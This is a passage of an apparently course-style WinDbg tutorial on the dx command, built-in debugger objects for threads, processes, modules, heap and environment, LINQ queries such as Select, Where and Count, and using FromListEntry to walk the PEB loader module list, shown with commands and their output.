Each of these built-in variables provides data related to the object it describes. For instance, `@$curprocess` is a built-in variable that describes the current process being debugged and provides objects related to its state, such as its loaded modules. Similarly, `@$curthread` describes the state of the thread currently in focus and provides information about its call stack, registers, and `TEB`.

We can also define our own variables and work with them, which will be very useful later on:

```shell
0:026> dx @$a=5, @$b=9, @$a+@$b
@$a=5, @$b=9, @$a+@$b : 14

0:026> dx @$magic=((_IMAGE_DOS_HEADER*)0x00007ff7`e2f80000)->e_magic
@$magic=((_IMAGE_DOS_HEADER*)0x00007ff7`e2f80000)->e_magic : 0x5a4d [Type: unsigned short]

0:026> dx @$magic
@$magic          : 0x5a4d [Type: unsigned short]
```

All the variables we define can be found in `DebuggerVariables.vars`:

```shell
0:026> dx Debugger.State.DebuggerVariables.vars

    a                : 5
    b                : 9
    magic            : 0x5a4d [Type: unsigned short]
```

---

## Current Thread & its Components

The built-in variable `@$curthread` provides six attributes related to the currently focused thread. As a reminder, the thread focus can be changed using the `~[thread_id]s` command.

```shell
0:003> dx @$curthread

@$curthread                 : ntdll!TppWorkerThread (00007ffe`4f31d110)  [Switch To]
    Id               : 0x3f28
    Index            : 0x3
    Name           
    Stack  
    Registers 
    Environment
	
```

As demonstrated earlier, the `-r` parameter allows us to control the recursion depth. By increasing the depth, we can reveal more sub-nodes of the object:

```shell
0:000> dx -r2 @$curthread

@$curthread                 : htb_ex_clang_obf!mainCRTStartup (00007ff6`e057166c)  [Switch To]
    Id               : 0x7a3c
    Index            : 0x0
    Name            
        Length           : 0x0
    Stack           
        Frames          
        Attributes      
    Registers       
        User            
        SIMD            
        FloatingPoint   
        CET             
    Environment     
        EnvironmentBlock [Type: _TEB]
```

To dive deeper into the stack of the current thread, we can use the `dx` command with the `-r2` parameter. This command reveals stack frames and the stack attributes, which include the start and end addresses of the memory space reserved for the focused thread's stack:

```shell
0:000> dx -r2 @$curthread.Stack

@$curthread.Stack                
    Frames          
        [0x0]            : KERNELBASE!VirtualAlloc [Switch To]
        [0x1]            : htb_ex_clang_obf!main + 0x10c [Switch To]
        [0x2]            : htb_ex_clang_obf!invoke_main + 0x22 [Switch To]
        [0x3]            : htb_ex_clang_obf!__scrt_common_main_seh + 0x10c [Switch To]
        [0x4]            : KERNEL32!BaseThreadInitThunk + 0x14 [Switch To]
        [0x5]            : ntdll!RtlUserThreadStart + 0x21 [Switch To]
    Attributes      
        StackBase        : 0xbe1a700000
        StackLimit       : 0xbe1a6fd000
```

To view detailed attributes of a specific stack frame by selecting its ID, we use the `dx` command while focusing on the frame attributes. We examine the information from the first frame, which has an index of `0x0`. This frame contains details such as the address of the currently executing instruction, the function's return address, its name, and other relevant information:

```shell
0:000> dx -r2 @$curthread.Stack.Frames[0x0].Attributes

	IsInlineFrame    : false
    InstructionOffset : 0x7ffe4cfee580
    ReturnOffset     : 0x7ff6e057110c
    FrameOffset      : 0xbe1a6ffa70
    StackOffset      : 0xbe1a6ffa78
    FuncTableEntry   : 0x0
    Virtual          : 1
    FrameNumber      : 0x0
    SourceInformation
        FunctionName     : VirtualAlloc
        FunctionAddress  : 0x7ffe4cfee580
        FunctionOffset   : 0x0
        Module           : C:\WINDOWS\System32\KERNELBASE.dll
```

---

## Registers

The `Registers` section contains various groups of CPU registers. The general-purpose registers are found under `User`, while registers used for `SIMD` (Single Instruction, Multiple Data) operations are grouped under `SIMD`, and those dedicated to floating-point calculations are categorized under `FloatingPoint`. A less commonly known group of registers is associated with [Control-Flow Enforcement Technology](https://www.intel.com/content/www/us/en/developer/articles/technical/technical-look-control-flow-enforcement-technology.html) (CET), an exploit mitigation feature currently being deployed on systems with newer CPUs. CET introduces registers such as the Shadow Stack Pointer (SSP), which points to the beginning of the shadow stack for threads in CET-compatible processes.
 
```shell
0:000> dx  @$curthread.Registers
    User            
    SIMD            
    FloatingPoint   
    CET

0:026> dx @$curthread.Registers.User.rax
@$curthread.Registers.User.rax : 0xb5fa8ba000

0:026> dx @$curthread.Registers.CET.ssp
@$curthread.Registers.CET.ssp : 0x0

0:026> dx @$curthread.Registers.SIMD.xmm0
@$curthread.Registers.SIMD.xmm0 :            0            0            0            0
    Length           : 0x33	
```

---

## Current Process

Since `@$curprocess` is the attribute with the highest level of abstraction, it inherently encompasses all internal attributes of a process. The built-in variable `@$curprocess` provides access to all the necessary attributes specific to the process currently being debugged:

```shell
2:006> dx @$curprocess

@$curprocess                 : cmd.exe [Switch To]
    Name             : cmd.exe
    Id               : 0x8f0c
    Index            : 0x2
    Handle           : 0x860
    Threads         
    Modules         
    Environment     
    Attributes      
    Devices         
    Io              
    Memory                 
    Io         
```

We can visualize the threads of the process using `@$curprocess`, similar to how we previously used `@$curthread`. In the following instance, we list the current call stack frame for each thread associated with the process:

```shell
0:024> dx @$curprocess.Threads

@$curprocess.Threads                
    [0x3060]         : powershell!wmainCRTStartup (00007ff6`9d8e42a0)  [Switch To]
    [0x3220]         : ntdll!TppWorkerThread (00007ffc`d93bd110)  [Switch To]
    [0x5d98]         : ntdll!TppWorkerThread (00007ffc`d93bd110)  [Switch To]
    [0x1e8]          : ntdll!TppWorkerThread (00007ffc`d93bd110)  [Switch To]
    [0x3364]         : clr!DebuggerRCThread::ThreadProcStatic (00007ffc`a7c57610)  [Switch To]
    [0x4f64]         : clr!Thread::intermediateThreadProc (00007ffc`a7c65860)  [Switch To]
    <SNIP>
```

Similarly, we can access each thread's attributes. In this case, we display the call stack frames of the thread with a TID of `0x3060`:

```shell
0:024> dx -r1 @$curprocess.Threads[0x3060].Stack.Frames

@$curprocess.Threads[0x3060].Stack.Frames                
    [0x0]            : ntdll!NtWaitForMultipleObjects + 0x14 [Switch To]
    [0x1]            : KERNELBASE!WaitForMultipleObjectsEx + 0xf0 [Switch To]
    [0x2]            : clr!WaitForMultipleObjectsEx_SO_TOLERANT + 0x62 [Switch To]
    [0x3]            : clr!Thread::DoAppropriateWaitWorker + 0x206 [Switch To]
    [0x4]            : clr!Thread::DoAppropriateWait + 0x7d [Switch To]
    [0x5]            : clr!WaitHandleNative::CorWaitOneNative + 0x153 [Switch To]
    [0x6]            : mscorlib_ni!System.Threading.WaitHandle.InternalWaitOne + 0x1c [Switch To]
    [0x7]            : mscorlib_ni!System.Threading.WaitHandle.WaitOne + 0x2f [Switch To]
```


### Current Process - Modules


Similarly, we can access the process modules. We access the first loaded module located at the offset `0x0`, which corresponds to the process itself:

```shell
0:024> dx -r2 @$curprocess.Modules[0x0]

@$curprocess.Modules[0x0]                 : C:\WINDOWS\System32\WindowsPowerShell\v1.0\powershell.exe
    BaseAddress      : 0x7ff69d8e0000
    Name             : C:\WINDOWS\System32\WindowsPowerShell\v1.0\powershell.exe
        Length           : 0x39
    Size             : 0x72000
    Attributes      
        PrimaryCompiler  : Unknown
    Contents        
        Headers         
        Directories     
        Resources       
        Imports         
        DelayImports    
        Exports         
        DebugInfo       
        Version          : VS_VERSION_INFO
        Sections        
    Symbols          : [SymbolModule]powershell
        Name             : powershell
        SymbolKind       : SymbolModule
        Children        
        Filtered_Children
        ImageName        : C:\WINDOWS\System32\WindowsPowerShell\v1.0\powershell.exe
        BaseLocation     : 0x7ff69d8e0000
        Version         
```

We can then retrieve information such as the functions exported by a specific module. We are obtaining the exports of `ntdll.dll`, which is the last entry in the modules list. Notice that we have used `Last()` to specify that we want the last element. `Last()` is one of the LINQ methods that we will explore in more detail later.

```shell
0:026> dx @$curprocess.Modules.Last().Contents.Exports

@$curprocess.Modules.Last().Contents.Exports                
    [0x0]            : Function export by ordinal #0
    [0x1]            : Function export of 'A_SHAFinal'
    [0x2]            : Function export of 'A_SHAInit'
    [0x3]            : Function export of 'A_SHAUpdate'
    [0x4]            : Function export of 'AlpcAdjustCompletionListConcurrencyCount'
    [0x5]            : Function export of 'AlpcFreeCompletionListMessage'
    [0x6]            : Function export of 'AlpcGetCompletionListLastMessageInformation'
    [0x7]            : Function export of 'AlpcGetCompletionListMessageAttributes'
    [0x8]            : Function export of 'AlpcGetHeaderSize'
    [0x9]            : Function export of 'AlpcGetMessageAttribute'
    <SNIP>
```

From the few examples we've seen so far, it's clear that we can replace a whole set of native commands such as `k`, `r`, and `!dh` simply by using `dx` and debugger objects. This modularity and efficiency are part of what makes WinDbg so powerful.


### Current Process - Memory

The built-in `@$curprocess` variable also provides information about the process heap through the `Memory.ManagedHeap` object. The `Objects` attribute of `ManagedHeap` gives the memory address of each dynamically allocated object in the heap, along with its size and type. In the following example, we examine the objects allocated in the `powershell.exe` process heap:

```shell
0:024> dx -r1 @$curprocess.Memory.ManagedHeap.Objects

@$curprocess.Memory.ManagedHeap.Objects                
    [0x0]            : 0x18b1cd91048   size = a0   type = System.Exception
    [0x1]            : 0x18b1cd910e8   size = a0   type = System.OutOfMemoryException
    [0x2]            : 0x18b1cd91188   size = a0   type = System.StackOverflowException
    [0x3]            : 0x18b1cd91228   size = a0   type = System.ExecutionEngineException
    [0x4]            : 0x18b1cd912c8   size = a0   type = System.Threading.ThreadAbortException
    [0x5]            : 0x18b1cd91368   size = a0   type = System.Threading.ThreadAbortException
    [0x6]            : 0x18b1cd91408   size = 18   type = System.Object
    [0x7]            : 0x18b1cd91420   size = 20   type = System.String
    [0x8]            : 0x18b1cd91440   size = 30   type = System.SharedStatics
    [0x9]            : 0x18b1cd91470   size = 70   type = System.String
    [0xa]            : 0x18b1cd914e0   size = a0   type = System.String
    <SNIP>
    [0x58]           : 0x18b1cd927a8   size = 68   type = string[]
    [0x59]           : 0x18b1cd92810   size = 20   type = int[]
    [0x5a]           : 0x18b1cd92830   size = 20   type = int[]
    [0x5b]           : 0x18b1cd92850   size = 20   type = string[]
```

`Memory.ManagedHeap.ObjectsByType` organizes and lists the objects in the heap by their type. Rather than displaying all objects individually, it groups them by type, offering a summary that includes the number of objects of each type and their specific details. This is particularly useful for analyzing the distribution of object types within the process heap at a specific point in execution:

```shell
0:024> dx -r1 @$curprocess.Memory.ManagedHeap.ObjectsByType

    [0x0]            : [0x00000020 bytes (       1 objects): System.Configuration.Internal.ConfigSystem
    [0x1]            : [0x00000630 bytes (      22 objects): System.Reflection.Emit.DynamicResolver
    [0x2]            : [0x00000048 bytes (       3 objects): System.Management.Automation.ParameterCollectionType
    [0x3]            : [0x00000348 bytes (       7 objects): System.Management.Automation.ScriptParameterBinderController
    [0x4]            : [0x0000d970 bytes (    1411 objects): System.Reflection.ParameterInfo[]
    [0x5]            : [0x000000a0 bytes (       1 objects): System.OutOfMemoryException
    [0x6]            : [0x00000780 bytes (      30 objects): System.Management.Automation.Language.CommandParameterAst
```

### Current Process - Environment

`@$curprocess` also contains objects related to the process execution environment, such as a pointer to its `PEB`.

```shell
0:024> dx -r1 @$curprocess.Environment.EnvironmentBlock

@$curprocess.Environment.EnvironmentBlock                 [Type: _PEB]
    [+0x000] InheritedAddressSpace : 0x0 [Type: unsigned char]
    [+0x001] ReadImageFileExecOptions : 0x0 [Type: unsigned char]
    [+0x002] BeingDebugged    : 0x1 [Type: unsigned char]
    [+0x003] BitField         : 0x4 [Type: unsigned char]
    [+0x003 ( 0: 0)] ImageUsesLargePages : 0x0 [Type: unsigned char]
    [+0x003 ( 1: 1)] IsProtectedProcess : 0x0 [Type: unsigned char]
    [+0x003 ( 2: 2)] IsImageDynamicallyRelocated : 0x1 [Type: unsigned char]
    [+0x003 ( 3: 3)] SkipPatchingUser32Forwarders : 0x0 [Type: unsigned char]
```


### Current Process - Attributes

The `Attributes` property lists all the attributes of a process defined in its runtime environment, including environment variables and certain paths:

```shell
0:024> dx -r1 @$curprocess.Attributes

	CommandLine      : powershell
    CurrentDirectory : C:\Users\Bob\
    DllPath         
    Environment     


0:024> dx -r1 @$curprocess.Attributes.Environment

    Address          : 0x18b356c4240
    Variables       


0:024> dx -r1 @$curprocess.Attributes.Environment.Variables

    [0x0]            : =::=::\
    [0x1]            : =C:=C:\Users\Bob`
    [0x2]            : ALLUSERSPROFILE=C:\ProgramData
    [0x3]            : APPDATA=C:\Users\Bob\AppData\Roaming
    [0x4]            : CommonProgramFiles=C:\Program Files\Common Files
    [0x5]            : CommonProgramFiles(x86)=C:\Program Files (x86)\Common Files
    [0x6]            : CommonProgramW6432=C:\Program Files\Common Files
    [0x7]            : COMPUTERNAME=Bob
    [0x8]            : ComSpec=C:\WINDOWS\system32\cmd.exe
```

In the example above, `0x18b356c4240` is the address of the environment variables, which reside within the process heap. We can dump the first 100 bytes of memory in that specific address as follows:

```shell
0:024> db 0x18b356c4240 L100

0000018b`356c4240  3d 00 3a 00 3a 00 3d 00-3a 00 3a 00 5c 00 00 00  =.:.:.=.:.:.\...
0000018b`356c4250  3d 00 43 00 3a 00 3d 00-43 00 3a 00 5c 00 55 00  =.C.:.=.C.:.\.U.
0000018b`356c4260  73 00 65 00 72 00 73 00-5c 00 61 00 64 00 6d 00  s.e.r.s.\.a.d.m.
0000018b`356c4270  69 00 6e 00 00 00 41 00-4c 00 4c 00 55 00 53 00  i.n...A.L.L.U.S.
0000018b`356c4280  45 00 52 00 53 00 50 00-52 00 4f 00 46 00 49 00  E.R.S.P.R.O.F.I.
0000018b`356c4290  4c 00 45 00 3d 00 43 00-3a 00 5c 00 50 00 72 00  L.E.=.C.:.\.P.r.
0000018b`356c42a0  6f 00 67 00 72 00 61 00-6d 00 44 00 61 00 74 00  o.g.r.a.m.D.a.t.
0000018b`356c42b0  61 00 00 00 41 00 50 00-50 00 44 00 41 00 54 00  a...A.P.P.D.A.T.
0000018b`356c42c0  41 00 3d 00 43 00 3a 00-5c 00 55 00 73 00 65 00  A.=.C.:.\.U.s.e.
0000018b`356c42d0  72 00 73 00 5c 00 61 00-64 00 6d 00 69 00 6e 00  r.s.\.a.d.m.i.n.
0000018b`356c42e0  5c 00 41 00 70 00 70 00-44 00 61 00 74 00 61 00  \.A.p.p.D.a.t.a.
0000018b`356c42f0  5c 00 52 00 6f 00 61 00-6d 00 69 00 6e 00 67 00  \.R.o.a.m.i.n.g.
0000018b`356c4300  00 00 43 00 6f 00 6d 00-6d 00 6f 00 6e 00 50 00  ..C.o.m.m.o.n.P.
0000018b`356c4310  72 00 6f 00 67 00 72 00-61 00 6d 00 46 00 69 00  r.o.g.r.a.m.F.i.


0:024> !address 0x18b356c4240

Usage:                  Heap
<SNIP>
```


# Language Integrated Query (LINQ) Methods

WinDbg supports [LINQ (Language Integrated Query)](https://learn.microsoft.com/en-us/windows-hardware/drivers/debugger/using-linq-with-the-debugger-objects), a powerful feature that enables querying and manipulating data directly within the debugging environment. LINQ provides an intuitive and flexible approach for analyzing and aggregating data, simplifying complex tasks related to data retrieval and transformation. In this section, we will explore how to leverage these methods to efficiently interact with debugging objects and enhance data analysis workflows.

For instance, LINQ methods like `Where` enable filtering of collections based on specified conditions, while `Select` is used to project specific properties or transform data into a different format. The `OrderBy` method allows for sorting data based on given criteria, and `GroupBy` helps in organizing data into groups. Additionally, methods like `First`, `Single`, and `Last` retrieve specific elements from collections based on their position. Let's take a look at some use cases of how these methods can be used with some of the objects we've looked at above.

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

We can attach the debugger to a running process, such as `powershell.exe`, or by starting a process from the WinDbg menu. Let's explore some of these methods.

As we've already seen, the ``Last`` method allows us to retrieve the last element of a list, in this case the list of process modules:


```shell
0:026> dx @$curprocess.Modules.Last()

@$curprocess.Modules.Last()                 : C:\Windows\SYSTEM32\ntdll.dll [Force Symbol Reload]
    BaseAddress      : 0x7ffb4abd0000
    Name             : C:\Windows\SYSTEM32\ntdll.dll
    Size             : 0x217000
    SymbolType       : PDB (Public)
    SymbolSource     : C:\ProgramData\Dbg\sym\ntdll.pdb\09F4753312350AEBF684AB6E5DFF76A61\ntdll.pdb
    Attributes      
    Contents        
    Symbols          : [SymbolModule]ntdll
```

---

## Select Method

We can use the `Select` method to extract specific members from the objects in a list. In the example below, we are only interested in retrieving the module name. The LINQ model implemented in WinDbg is inspired by the C# language and shares many of its features, such as the use of lambda functions to pass custom logic to LINQ methods. In the following expression, `m` acts as the lambda function parameter, representing each element in the list—in this case, a module:

```shell
0:026> dx @$curprocess.Modules.Select(m => m.Name)

    <SNIP>
    [0x4a]           : C:\Windows\System32\USER32.dll
    [0x4b]           : C:\Windows\System32\IMM32.DLL
    [0x4c]           : C:\Windows\System32\SHCORE.dll
    [0x4d]           : C:\Windows\System32\ADVAPI32.dll
    [0x4e]           : C:\Windows\System32\WS2_32.dll
    [0x4f]           : C:\Windows\SYSTEM32\ntdll.dll
```

---

## New Operator

We can use the `new` operator ([as in C#](https://learn.microsoft.com/en-us/dotnet/csharp/fundamentals/types/anonymous-types)) to create a temporary anonymous object, allowing us to encapsulate specific types of data. In this case, we want our anonymous object to contain only the module name and its base address:

```shell
0:026> dx -r2 @$curprocess.Modules.Select(m => new { Name = m.Name, BaseAddress = m.BaseAddress })

    <SNIP>
    [0x4b]          
        Name             : C:\Windows\System32\IMM32.DLL
        BaseAddress      : 0x7ffb4a200000
    [0x4c]          
        Name             : C:\Windows\System32\SHCORE.dll
        BaseAddress      : 0x7ffb4a460000
    [0x4d]          
        Name             : C:\Windows\System32\ADVAPI32.dll
        BaseAddress      : 0x7ffb4a9f0000
    [0x4e]          
        Name             : C:\Windows\System32\WS2_32.dll
        BaseAddress      : 0x7ffb4aab0000
    [0x4f]          
        Name             : C:\Windows\SYSTEM32\ntdll.dll
        BaseAddress      : 0x7ffb4abd0000

```

`dx` gives us the option of displaying the results in a table by using the `-g` (grid) option:

```shell
0:026> dx -g @$curprocess.Modules.Select(m => new { Name = m.Name, BaseAddress = m.BaseAddress })

================================================================================================
=           = Name                                                         = BaseAddress       =
================================================================================================
= [0x0]     - C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe    - 0x7ff7e2f80000    =
= [0x1]     - C:\Windows\Microsoft.Net\assembly\GAC_64\System.Transacti... - 0x7ffa8c330000    =
= [0x2]     - C:\Windows\assembly\NativeImages_v4.0.30319_64\System.Man... - 0x7ffab0a50000    =
= [0x3]     - C:\Windows\assembly\NativeImages_v4.0.30319_64\System.Num... - 0x7ffae0ed0000    =
= [0x4]     - C:\Windows\assembly\NativeImages_v4.0.30319_64\System.Dir... - 0x7ffae97f0000    =
= [0x5]     - C:\Windows\assembly\NativeImages_v4.0.30319_64\System.Man... - 0x7ffafe5e0000    =
= [0x6]     - C:\Windows\assembly\NativeImages_v4.0.30319_64\System.Xml... - 0x7ffafe8b0000    =
= [0x7]     - C:\Windows\assembly\NativeImages_v4.0.30319_64\System.Con... - 0x7ffaff170000    =
= [0x8]     - C:\Windows\assembly\NativeImages_v4.0.30319_64\System.Cor... - 0x7ffaff3d0000    =
= [0x9]     - C:\Windows\assembly\NativeImages_v4.0.30319_64\System\d9c... - 0x7ffb00160000    =
= [0xa]     - C:\Windows\Microsoft.NET\Framework64\v4.0.30319\clrjit.dll   - 0x7ffb00d90000    =
  <SNIP>
```

---

## Where Method

Suppose we now want to search for a specific module. We can use the `Where` method to achieve this in two different ways: either by comparing the name of the module we're looking for or by using the `Contains()` method to check if the name includes a particular string. Here, we demonstrate both approaches to search for `ntdll.dll`:

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note that in <code>m.Name</code>, the <code>Name</code> refers to the member of the anonymous type created using <code>new</code>, and not to the <code>Name</code> member of the initial object.</p>
    </div>
</div>

```shell
0:026> dx -g @$curprocess.Modules.Select(m => new { Name = m.Name, BaseAddress = m.BaseAddress }).Where(m => m.Name == "C:\\Windows\\SYSTEM32\\ntdll.dll")

====================================================================
=           = Name                             = BaseAddress       =
====================================================================
= [0x4f]    - C:\Windows\SYSTEM32\ntdll.dll    - 0x7ffb4abd0000    =
====================================================================

0:026> dx -g @$curprocess.Modules.Select(m => new { Name = m.Name, BaseAddress = m.BaseAddress }).Where(m => m.Name.Contains("ntdll"))
====================================================================
=           = Name                             = BaseAddress       =
====================================================================
= [0x4f]    - C:\Windows\SYSTEM32\ntdll.dll    - 0x7ffb4abd0000    =
====================================================================
```

---

## Count Method

The `Count` method enables us to determine the number of elements in the list, in this case, the number of threads in the process:

```shell
0:026> dx @$curprocess.Threads.Count(),d

@$curprocess.Threads.Count(),d : 27
```

In the following instance, we count the number of frames in each thread's stack. The thread's TID (Thread ID) and the corresponding number of frames in its stack are displayed:

```shell
0:026> dx -g @$curprocess.Threads.Select(p => new { TID = p.Id, FramesCount = p.Stack.Frames.Count() }),d

=======================================
=            = (+) TID  = FramesCount =
=======================================
= [14736]    - 14736    - 43          =
= [2160]     - 2160     - 4           =
= [14440]    - 14440    - 4           =
= [21440]    - 21440    - 4           =
= [4624]     - 4624     - 7           =
= [26492]    - 26492    - 11          =
= [13456]    - 13456    - 8           =
= [22164]    - 22164    - 4           =
= [19032]    - 19032    - 4           =
=======================================
```

---

## Nested Methods

Methods can be nested within one another. The following example illustrates this concept. We aim to obtain the number of frames within each thread's stack, as well as the value of its stack pointer:

```shell
0:026> dx -g @$curprocess.Threads.Select(t => new { TID = (int)t.Id, FramesCount = (int)t.Stack.Frames.Count(), StackPointer = t.Registers.User.rsp })

==========================================================
=             = TID      = FramesCount = StackPointer    =
==========================================================
= [0x3990]    - 14736    - 43          - 0xb5faa7cf18    =
= [0x870]     - 2160     - 4           - 0xb5faaffb68    =
= [0x3868]    - 14440    - 4           - 0xb5fab7fa08    =
= [0x53c0]    - 21440    - 4           - 0xb5fabffa88    =
= [0x1210]    - 4624     - 7           - 0xb5fac7f8e8    =
= [0x677c]    - 26492    - 11          - 0xb5facff428    =
= [0x3490]    - 13456    - 8           - 0xb5fad7f578    =
= [0x5694]    - 22164    - 4           - 0xb5fadff6c8    =
= [0x4a58]    - 19032    - 4           - 0xb5fae7f998    =
==========================================================
```

In the following example, we take it a step further and retrieve the IDs of threads whose execution flow is halted at a specific address. Here, we are searching for threads stopped at `NtWaitSingleObject+0x14`. To achieve this, we extract the instruction pointer (`IP`) from the frame attributes, allowing us to identify the TIDs of threads that meet this condition:

```shell
0:032> dx @$curprocess.Threads.Select(t => new { ID = t.Id, Frames = t.Stack.Frames }).Where(f => (void*)f.Frames[0x0].Attributes.InstructionOffset == &ntdll!NtWaitForSingleObject+0x14).Select(t => t.ID),d

    [15972]          : 15972
    [28460]          : 28460
    [14784]          : 14784
    [6192]           : 6192
    [33660]          : 33660
    [20204]          : 20204
    [5904]           : 5904
    [10284]          : 10284
    <SNIP>
```

We aim to retrieve the threads whose execution flow is stopped within a member function of `ntdll.dll`. To achieve this, we first obtain `ntdll`'s base address from the `BaseAddress` member and calculate its end address by adding its size to the `BaseAddress`. We then store these two values in variables, which we will later use to determine whether the instruction pointer falls within this memory range. As a result, we find that 32 threads satisfy this condition, meaning 32 threads are currently executing within `ntdll.dll`:

```shell
0:032> dx @$ntdllStart = @$curprocess.Modules.Where(m => m.Name.Contains("ntdll")).Select(m => m.BaseAddress).First()
[...] : 0x7ffb4abd0000

0:032> dx @$ntdllEnd = @$curprocess.Modules.Where(m => m.Name.Contains("ntdll")).Select(m => (m.BaseAddress + m.Size)).First()
[...] : 0x7ffb4ade7000

0:032> dx @$curprocess.Threads.Select(t => new { ID = t.Id, IP = t.Stack.Frames.First().Attributes.InstructionOffset}).Where(t => (t.IP > @$ntdllStart && t.IP < @$ntdllEnd)).Count(),d
[...] : 32
```

In the following example, we explore two methods to identify the name of the module where the execution flow is currently located. The first approach involves using the instruction pointer from `@$rip`, while the second approach determines the module containing the address pointed to by `@$rsp`:

```shell
0:010> dx -r1 @$curprocess.Modules.Where(p => p.BaseAddress <= @rip && @rip < (p.BaseAddress+p.Size)).Select(p => p.Symbols.Name)
    <SNIP>

    [0x52]           : ntdll

0:010> dx -r1 @$curprocess.Modules.Where(p => p.BaseAddress <= *(void**)@rsp && *(void**)@rsp < (p.BaseAddress+p.Size)).Select(p => p.Symbols.Name)
    <SNIP>

    [0x52]           : ntdll
```

In this example, we use the `Any` method to retrieve details about each module containing a function named `CreateProcessA`, which identifies `kernel32.dll` and `kernelbase.dll`. The `Any` operator is employed here to verify whether at least one element in the Exports collection meets the specified condition:

```shell
0:032> dx -r2 @$curprocess.Modules.Where(m => m.Contents.Exports.Count() > 0 && m.Contents.Exports.Any(e => e.Name == "CreateProcessA"))
            
    <SNIP>
    [0x38]           : C:\Windows\System32\KERNELBASE.dll [Force Symbol Reload]
        BaseAddress      : 0x7ffb48280000
        Name             : C:\Windows\System32\KERNELBASE.dll
        Size             : 0x3ba000
        SymbolType       : PDB (Public)
        SymbolSource     : C:\ProgramData\Dbg\sym\kernelbase.pdb\AFF8A9068BB175FF18BFE4AEAFFD6FEF1\kernelbase.pdb
        Attributes      
        Contents        
        Symbols          : [SymbolModule]KERNELBASE

    <SNIP>

    [0x44]           : C:\Windows\System32\KERNEL32.DLL [Force Symbol Reload]
        BaseAddress      : 0x7ffb49b70000
        Name             : C:\Windows\System32\KERNEL32.DLL
        Size             : 0xc4000
        SymbolType       : PDB (Public)
        SymbolSource     : C:\ProgramData\Dbg\sym\kernel32.pdb\3C916BC87B53DEA9AB528CE5DBA9748F1\kernel32.pdb
        Attributes      
        Contents        
        Symbols          : [SymbolModule]KERNEL32
```

---

## The FromListEntry Utility Function

We previously discussed how `Debugger.Utility` provides utility functions that can be used directly with `dx`. Now, let’s explore their applications in more detail.

In WinDbg, the `FromListEntry` function can be used to retrieve a collection of data structures that are interconnected through a `LIST_ENTRY` structure. This function is particularly useful for traversing doubly linked lists commonly found in the operating system's internal data structures:

```shell
Debugger.Utility.Collections.FromListEntry
```

The following case can be used as a concrete example. We want to enumerate the modules loaded by the currently debugged process. First, we need to locate the address of the `Ldr` (Loader Data) field within the `PEB` (Process Environment Block) as this field points to a `_PEB_LDR_DATA` structure, containing information about the loaded modules.

The following command uses the `dt` command to show the `Ldr` field of the PEB structure. The result indicates that `Ldr` is located at address `0x00007ffd9b15c4c0` and is of type `_PEB_LDR_DATA`:

```shell
2:006> dt _PEB @$peb Ldr

ntdll!_PEB
   +0x018 Ldr : 0x00007ffd`9b15c4c0 _PEB_LDR_DATA
```

Next, using the address of `Ldr`, we retrieve the list of loaded modules from the `InMemoryOrderModuleList` field within the `_PEB_LDR_DATA` structure. This list is a `doubly linked` list, where each element is of type `_LDR_DATA_TABLE_ENTRY`:

```shell
2:006> dt _PEB_LDR_DATA 0x00007ffd`9b15c4c0 InMemoryOrderModuleList
ntdll!_PEB_LDR_DATA

   +0x020 InMemoryOrderModuleList : _LIST_ENTRY [ 0x00000197`7f622d10 - 0x00000197`7f6267f0 ]
```

Thus, we can use the `Debugger.Utility.Collections.FromListEntry` function to create a collection of modules from the linked list starting at `0x000001977f622d10`. Each list entry is of type `_LDR_DATA_TABLE_ENTRY`, and traversal is performed using the `InMemoryOrderLinks` field. `InMemoryOrderLinks` is a member of the doubly linked list that connects the modules in the order they were loaded into memory. Therefore, we can specify the function arguments as follows:

```shell
2:006> dx @$modules = Debugger.Utility.Collections.FromListEntry(*(nt!_LIST_ENTRY*)0x00000197`7f622d10, "nt!_LDR_DATA_TABLE_ENTRY", "InMemoryOrderLinks")   

    [0x0]            [Type: _LDR_DATA_TABLE_ENTRY]
    [0x1]            [Type: _LDR_DATA_TABLE_ENTRY]
    [0x2]            [Type: _LDR_DATA_TABLE_ENTRY]
    [0x3]            [Type: _LDR_DATA_TABLE_ENTRY]
    [0x4]            [Type: _LDR_DATA_TABLE_ENTRY]
    [0x5]            [Type: _LDR_DATA_TABLE_ENTRY]
    [0x6]            [Type: _LDR_DATA_TABLE_ENTRY]
    [0x7]            [Type: _LDR_DATA_TABLE_ENTRY]
	<SNIP>
```

Note that here, we store the function's result in the `@$modules` variable. We can now display the modules' names by selecting the `FullDllName.Buffer` property of each module entry using the `Select` method.

The following expression takes each module from the ``@$modules`` collection, extracts the value of its ``FullDllName.Buffer``, and creates a new anonymous object with a property ``DllName`` containing this value. As a result, the command transforms the collection of modules into a new collection of objects, each with a single property ``DllName`` that holds the full path of the corresponding DLL:

```shell
2:006> dx -g @$modules.Select(p => new { DllName = p.FullDllName.Buffer})

======================================================================
=          = (+) DllName                                             =
======================================================================
= [0x0]    - 0x1977f6229c0 : "C:\WINDOWS\SYSTEM32\ntdll.dll"         =
= [0x1]    - 0x1977f623420 : "C:\WINDOWS\System32\KERNEL32.DLL"      =
= [0x2]    - 0x1977f623b00 : "C:\WINDOWS\System32\KERNELBASE.dll"    =
= [0x3]    - 0x1977f623760 : "C:\WINDOWS\System32\msvcrt.dll"        =
= [0x4]    - 0x1977f625a10 : "C:\WINDOWS\System32\combase.dll"       =
= [0x5]    - 0x1977f626430 : "C:\WINDOWS\System32\ucrtbase.dll"      =
= [0x6]    - 0x1977f6269b0 : "C:\WINDOWS\System32\RPCRT4.dll"        =
= [0x7]    - 0x1977f620000 : ""                                      =
======================================================================

```

To obtain more detailed information, such as the module's base address and entry point, we can expand our selection to include these fields. This command formats the output to include ``DllName``, ``DllBase``, and ``EntryPoint`` for each module:

```shell
2:006>  dx -g @$modules.Select(p => new { DllName = p.FullDllName.Buffer, DllBase = p.DllBase, EntryPoint = p.EntryPoint })

==============================================================================================================
=          = (+) DllName                                             = DllBase           = EntryPoint        =
==============================================================================================================
= [0x0]    - 0x1977f6229c0 : "C:\WINDOWS\SYSTEM32\ntdll.dll"         - 0x7ffd9aff0000    - 0x0               =
= [0x1]    - 0x1977f623420 : "C:\WINDOWS\System32\KERNEL32.DLL"      - 0x7ffd9a290000    - 0x7ffd9a2a7410    =
